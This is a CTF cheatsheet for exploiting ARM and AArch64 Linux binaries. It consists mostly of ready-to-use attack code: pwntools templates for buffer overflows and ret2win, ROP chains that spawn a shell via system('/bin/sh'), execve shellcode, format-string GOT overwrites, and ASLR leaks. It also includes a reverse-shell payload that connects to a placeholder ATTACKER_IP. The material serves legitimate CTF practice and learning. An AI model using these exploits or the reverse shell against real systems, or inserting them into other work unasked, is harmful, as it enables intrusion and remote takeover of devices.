# ARM PWN CTF Cheatsheet

## 1. ARM Architecture Fundamentals

### Registers
| Register | Alias | Purpose |
|----------|-------|---------|
| R0-R3 | a1-a4 | Function arguments & return value (R0) |
| R4-R11 | v1-v8 | Callee-saved (local variables) |
| R11 | FP | Frame pointer |
| R12 | IP | Intra-procedure scratch |
| R13 | SP | Stack pointer |
| R14 | LR | Link register (return address) |
| R15 | PC | Program counter |
| CPSR | - | Current Program Status Register (flags) |

### ARM vs Thumb Mode
- **ARM mode**: 32-bit instructions, PC aligned to 4 bytes
- **Thumb mode**: 16-bit instructions (Thumb-2 = mixed 16/32), PC aligned to 2 bytes
- **Mode switch**: LSB of branch target address: `0` = ARM, `1` = Thumb
- `BX R0` — branch to R0, switch mode based on R0[0]
- When crafting ROP gadgets, **add 1 to address** if target is Thumb code

### Calling Convention (AAPCS)
- Args: R0, R1, R2, R3 (remaining on stack)
- Return value: R0 (64-bit in R0:R1)
- Caller-saved: R0-R3, R12
- Callee-saved: R4-R11, LR, SP
- `BL func` saves return address in LR, not on stack

### Key Differences from x86
| x86 | ARM |
|-----|-----|
| `RET` pops from stack | `BX LR` or `POP {PC}` |
| `CALL` pushes return addr | `BL` stores in LR |
| Variable-length insns | Fixed 4B (ARM) or 2B (Thumb) |
| Little-endian only | Bi-endian (usually LE in CTF) |
| RIP-relative addressing | PC-relative loads common |

---

## 2. Toolchain & Environment Setup

### Cross-Compilation
```bash
# Install cross-compiler
sudo apt install gcc-arm-linux-gnueabihf g++-arm-linux-gnueabihf

# Compile ARM binary
arm-linux-gnueabihf-gcc -o vuln vuln.c -fno-stack-protector -z execstack -no-pie

# Static linking (no need for ARM libc on host)
arm-linux-gnueabihf-gcc -o vuln vuln.c -static -fno-stack-protector -z execstack
```

### Running ARM Binaries (QEMU)
```bash
# User-mode (single binary)
sudo apt install qemu-user qemu-user-static
qemu-arm ./vuln                          # ARM mode
qemu-arm -L /usr/arm-linux-gnueabihf ./vuln  # with sysroot for dynamic linking

# System-mode (full OS)
qemu-system-arm -M virt -kernel zImage -drive file=rootfs.img,format=raw -nographic

# With GDB stub
qemu-arm -g 1234 ./vuln                 # waits for GDB on port 1234
```

### GDB for ARM
```bash
# Install
sudo apt install gdb-multiarch

# Connect to QEMU
gdb-multiarch ./vuln
(gdb) target remote :1234
(gdb) set architecture arm
(gdb) break main
(gdb) continue

# Pwndbg/GEF work with gdb-multiarch
```

### Pwntools ARM Setup
```python
from pwn import *

context.arch = 'arm'          # 32-bit ARM
context.endian = 'little'
context.os = 'linux'

# For AArch64:
# context.arch = 'aarch64'
```

---

## 3. Buffer Overflow on ARM

### Stack Layout (ARM)
```
Higher addresses
+------------------+
| caller's frame   |
+------------------+
| saved LR         |  <-- return address (overwrite target)
| saved R11 (FP)   |
| saved R4-R10     |  <-- callee-saved (if pushed)
| local variables  |
| buffer[N]        |  <-- overflow starts here
+------------------+
| SP points here   |
Lower addresses
```

### Typical Prologue/Epilogue
```asm
; Prologue
PUSH {R4-R11, LR}       ; save callee-saved + return address
SUB  SP, SP, #0x40      ; allocate local space

; Epilogue
ADD  SP, SP, #0x40
POP  {R4-R11, PC}       ; restore regs + jump to saved LR via PC
```

### Finding Offset
```python
# With pwntools
from pwn import *
context.arch = 'arm'

# Generate cyclic pattern
payload = cyclic(200)

# After crash, find offset from PC value
# In GDB: info registers -> get PC value
offset = cyclic_find(0x61616171)  # value in PC at crash
```

### Ret2win (ARM)
```python
from pwn import *

context.arch = 'arm'
elf = ELF('./vuln')

offset = 68  # found via cyclic
win_addr = elf.symbols['win']

# If win() is Thumb code, set LSB
# win_addr |= 1

payload = b'A' * offset
payload += p32(win_addr)

p = process(['qemu-arm', '-L', '/usr/arm-linux-gnueabihf', './vuln'])
p.sendline(payload)
p.interactive()
```

---

## 4. ROP on ARM

### Key Gadget Patterns
```asm
; Return gadget (ARM equivalent of "ret")
POP {PC}

; Set R0 (first argument)
POP {R0, PC}

; Set R0 and R1
POP {R0, R1, PC}

; Function call via register
BLX R3          ; call R3, set LR
MOV PC, R3      ; jump to R3

; Stack pivot
POP {SP, PC}    ; move stack, then return

; Thumb gadgets (common in libc)
POP {R0, R1, R2, R3, PC}
```

### Finding Gadgets
```bash
# ROPgadget
ROPgadget --binary ./vuln --rawArch=arm --rawMode=arm
ROPgadget --binary ./vuln --rawArch=arm --rawMode=thumb

# ropper
ropper --file ./vuln --arch ARM
ropper --file ./vuln --arch ARMTHUMB

# pwntools
from pwn import *
elf = ELF('./vuln')
rop = ROP(elf)
rop.call('system', [next(elf.search(b'/bin/sh'))])
print(rop.dump())
```

### ROP Chain: system("/bin/sh")
```python
from pwn import *

context.arch = 'arm'
elf = ELF('./vuln')
libc = ELF('./libc.so.6')

# Leak libc address (via puts/printf GOT)
# ... (leak step) ...

libc_base = leaked_addr - libc.symbols['puts']
system = libc_base + libc.symbols['system']
bin_sh = libc_base + next(libc.search(b'/bin/sh'))

# Gadget: POP {R0, PC}
pop_r0_pc = libc_base + 0x.... # find with ROPgadget

payload  = b'A' * offset
payload += p32(pop_r0_pc)
payload += p32(bin_sh)          # R0 = "/bin/sh"
payload += p32(system)          # PC = system

p.sendline(payload)
p.interactive()
```

---

## 5. Shellcode (ARM)

### execve("/bin/sh", NULL, NULL) — ARM Mode (28 bytes)
```asm
.section .text
.global _start
_start:
    add  r0, pc, #12       @ r0 -> "/bin/sh"
    mov  r1, #0            @ argv = NULL
    mov  r2, #0            @ envp = NULL
    mov  r7, #11           @ __NR_execve = 11
    svc  #0                @ syscall
.ascii "/bin/sh\x00"
```

### execve — Thumb Mode (no nulls, 27 bytes)
```python
# Pwntools shellcraft
from pwn import *
context.arch = 'arm'

# Auto-generate
sc = shellcraft.arm.linux.sh()
print(sc)
payload = asm(sc)

# Or use a compact hand-rolled version:
shellcode = asm('''
    .thumb
    adr  r0, sh_str
    eor  r1, r1
    eor  r2, r2
    mov  r7, #11
    svc  #1
sh_str:
    .asciz "/bin/sh"
''')
```

### Reverse Shell Shellcode
```python
from pwn import *
context.arch = 'arm'

sc = shellcraft.arm.linux.connect('ATTACKER_IP', 4444)
sc += shellcraft.arm.linux.dupsh()
payload = asm(sc)
```

### Common Syscall Numbers (ARM Linux)
| Syscall | Number (R7) |
|---------|-------------|
| exit | 1 |
| read | 3 |
| write | 4 |
| open | 5 |
| execve | 11 |
| dup2 | 63 |
| socket | 281 |
| connect | 283 |
| mprotect | 125 |

---

## 6. Format String on ARM

### Key Differences from x86
- First 4 args in R0-R3, then stack → format string params start at **position 4** on stack (after R0-R3 are consumed)
- Direct parameter access: `%4$x` = first stack word

### Exploit Template
```python
from pwn import *

context.arch = 'arm'

# Leak stack / libc
payload = b'%4$x.%5$x.%6$x.%7$x'

# Arbitrary write (overwrite GOT)
target_addr = 0x00021024  # GOT entry
value = 0x00010550        # win function

# Split into two 16-bit writes
lo = value & 0xffff
hi = (value >> 16) & 0xffff

writes = {target_addr: lo, target_addr+2: hi}
payload = fmtstr_payload(4, writes, write_size='short')
```

---

## 7. Heap Exploitation on ARM

Same glibc malloc internals as x86, but pointer sizes differ for AArch64.

### ARM32 Chunk Layout
```
+------------------+
| prev_size (4B)   |
| size + flags (4B)|  ← P (PREV_INUSE), M, N bits
+------------------+
| fd (4B)          |  ← only when free
| bk (4B)          |
+------------------+
| user data        |
+------------------+
```

### Useful Heap Techniques (same as x86-glibc)
- **Fastbin dup** (double free → arbitrary alloc)
- **Tcache poisoning** (glibc ≥ 2.26)
- **Unsorted bin attack** (leak libc via fd/bk)
- **House of Force** (top chunk overwrite)
- **Safe-unlinking bypass** (glibc ≥ 2.27 has pointer mangling)

---

## 8. Protections & Bypasses

### Check Protections
```bash
checksec --file=./vuln
# Or in pwntools:
# print(ELF('./vuln').checksec())
```

| Protection | ARM Behavior | Bypass |
|-----------|-------------|--------|
| NX | Same as x86, stack not executable | ROP |
| Stack Canary | `__stack_chk_fail`, canary in stack | Leak via format string / info leak |
| ASLR | Randomizes stack/heap/libc | Leak addresses |
| PIE | Binary base randomized | Partial overwrite / leak |
| RELRO | Full = GOT read-only | Target `.fini_array`, `__malloc_hook` |

### ASLR Leak via puts (ARM)
```python
from pwn import *

context.arch = 'arm'
elf = ELF('./vuln')
rop = ROP(elf)

# Stage 1: leak puts@GOT
pop_r0_pc = rop.find_gadget(['pop {r0, pc}'])[0]
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main_addr = elf.symbols['main']

payload  = b'A' * offset
payload += p32(pop_r0_pc)
payload += p32(puts_got)
payload += p32(puts_plt)
payload += p32(main_addr)   # return to main for stage 2

p.sendline(payload)
leaked = u32(p.recv(4))
log.info(f"puts@libc = {hex(leaked)}")
```

---

## 9. AArch64 (ARM 64-bit) Notes

### Registers
| Register | Purpose |
|----------|---------|
| X0-X7 | Arguments + return (X0) |
| X8 | Syscall number (like R7 in ARM32) |
| X9-X15 | Temp (caller-saved) |
| X16-X17 | Intra-procedure (IP0/IP1) |
| X19-X28 | Callee-saved |
| X29 | Frame pointer (FP) |
| X30 | Link register (LR) |
| SP | Stack pointer |
| PC | Program counter |

### AArch64 Syscall Convention
- Syscall number in **X8** (not X7)
- Args in X0-X5
- `SVC #0` to invoke

### AArch64 execve Shellcode
```python
from pwn import *
context.arch = 'aarch64'
sc = shellcraft.aarch64.linux.sh()
payload = asm(sc)
```

### AArch64 ROP Differences
- Return via `RET` instruction (branches to X30/LR)
- Common gadget: `LDP X29, X30, [SP], #0x10; RET` (restores FP+LR, adjusts SP)
- Gadget search: `ROPgadget --binary ./vuln --rawArch=aarch64`

---

## 10. Pwntools Full Exploit Template (ARM32)

```python
#!/usr/bin/env python3
from pwn import *

# ─── Config ─────────────────────────────────────
binary = './vuln'
context.arch = 'arm'
context.log_level = 'info'

elf = ELF(binary)
# libc = ELF('./libc.so.6')

# ─── Connection ─────────────────────────────────
def conn():
    if args.REMOTE:
        return remote('challenge.ctf.com', 1337)
    elif args.GDB:
        return process(['qemu-arm', '-g', '1234', '-L',
                        '/usr/arm-linux-gnueabihf', binary])
    else:
        return process(['qemu-arm', '-L',
                        '/usr/arm-linux-gnueabihf', binary])

# ─── Exploit ────────────────────────────────────
def exploit():
    p = conn()

    offset = 68  # adjust per binary

    # === Stage 1: Leak libc ===
    rop1 = ROP(elf)
    rop1.puts(elf.got['puts'])
    rop1.call(elf.symbols['main'])

    payload1  = b'A' * offset
    payload1 += rop1.chain()

    p.sendlineafter(b'> ', payload1)
    leaked = u32(p.recv(4))
    log.success(f'puts leak: {hex(leaked)}')

    # libc_base = leaked - libc.symbols['puts']
    # system = libc_base + libc.symbols['system']
    # bin_sh = libc_base + next(libc.search(b'/bin/sh'))

    # === Stage 2: Shell ===
    # rop2 = ROP(libc)
    # rop2.system(bin_sh)
    # payload2 = b'A' * offset + rop2.chain()
    # p.sendlineafter(b'> ', payload2)

    p.interactive()

if __name__ == '__main__':
    exploit()
```

---

## 11. Quick Reference Commands

```bash
# Disassemble
arm-linux-gnueabihf-objdump -d ./vuln
arm-linux-gnueabihf-objdump -d -M force-thumb ./vuln   # force Thumb disasm

# Strings & symbols
arm-linux-gnueabihf-readelf -a ./vuln
arm-linux-gnueabihf-nm ./vuln

# Find gadgets
ROPgadget --binary ./vuln | grep "pop.*r0.*pc"
ropper --file ./vuln --search "pop {r0, pc}"

# Shellcode test
python3 -c "from pwn import *; context.arch='arm'; print(disasm(asm(shellcraft.sh())))"

# Debug with GDB
qemu-arm -g 1234 -L /usr/arm-linux-gnueabihf ./vuln &
gdb-multiarch -q -ex 'target remote :1234' -ex 'b main' -ex 'c' ./vuln
```
